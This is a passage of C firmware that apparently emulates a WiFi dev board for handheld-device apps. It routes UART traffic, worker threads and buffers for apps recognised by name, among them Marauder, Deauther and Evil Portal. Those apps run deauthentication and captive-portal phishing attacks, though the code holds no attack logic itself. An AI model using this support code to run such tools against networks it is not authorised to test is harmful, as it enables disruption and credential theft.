        strcmp(app_name, "Marauder GUI") == 0 || strcmp(app_name, "Ghost ESP") == 0 ||
        strcmp(app_name, "Deauther v2") == 0)
        B.proto = Cp0WifiProtoMarauder;
    /* Pwnagotchi display apps: no monitor mode on this chip, so they cannot
     * capture. Keep them alive and show a message (see pwn_worker). */
    else if(strcmp(app_name, "Flipagotchi") == 0 || strcmp(app_name, "Pwnpal") == 0)
        B.proto = Cp0WifiProtoPwn;
    else if(strcmp(app_name, "Evil Portal") == 0)
        B.proto = Cp0WifiProtoEvilPortal;
}

bool cp0_wifi_board_active(void) {
    return B.proto != Cp0WifiProtoNone;
}

void cp0_wifi_board_attach(void) {
    if(!cp0_wifi_board_active() || B.attached) return;
    B.cmd = furi_stream_buffer_alloc(CP0_WIFI_CMD_RING, 1);
    B.rsp = furi_stream_buffer_alloc(CP0_WIFI_RSP_RING, 1);
    B.total = 0;
    B.index = 0;
    B.running = true;
    cp0_wifi_proc_set_abort(false);
    B.worker = furi_thread_alloc_ex("WifiBoard", 8 * 1024, cp0_wifi_worker, NULL);
    furi_thread_start(B.worker);
    B.attached = true;
    FURI_LOG_I(TAG, "attached (proto %d)", B.proto);
}

void cp0_wifi_board_detach(void) {
    if(!B.attached) return;
    B.running = false;
    /* If the worker is inside a scan/curl, abort it so the app exit is prompt
     * instead of waiting out the command timeout. */
    cp0_wifi_proc_set_abort(true);
    furi_thread_join(B.worker);
    cp0_wifi_proc_set_abort(false);
    furi_thread_free(B.worker);
    B.worker = NULL;
    furi_stream_buffer_free(B.cmd);
    furi_stream_buffer_free(B.rsp);
    B.cmd = B.rsp = NULL;
    B.attached = false;
    /* The foreground WiFi app is done with the UART: stop routing it, so a
     * later built-in app on the USART (e.g. the USB-UART Bridge) gets the real
     * TTY and furi_hal_gpio_read(PC0) stops being forced low. */
    B.proto = Cp0WifiProtoNone;
}

void cp0_wifi_board_tx(const uint8_t* data, size_t len) {
    if(!B.attached || !B.cmd) return;
    /* Apps send a command in one tight loop that never yields, so a burst
     * larger than the ring would be dropped. Block with a timeout: the send
     * yields to the worker, which drains the ring and lets us continue. This
     * keeps whole bursts (e.g. an IFTTT config, or an Evil Portal HTML page)
     * intact without a giant buffer. */
    size_t off = 0;
    while(off < len && B.running) {
        size_t n = furi_stream_buffer_send(B.cmd, data + off, len - off, 100);
        if(n == 0) break; /* worker stalled; give up rather than hang */
        off += n;
    }
}

bool cp0_wifi_board_rx_available(void) {
    return B.attached && B.rsp && furi_stream_buffer_bytes_available(B.rsp) > 0;
}

size_t cp0_wifi_board_rx(uint8_t* out, size_t max) {
    if(!B.attached || !B.rsp) return 0;
    return furi_stream_buffer_receive(B.rsp, out, max, 0);
}
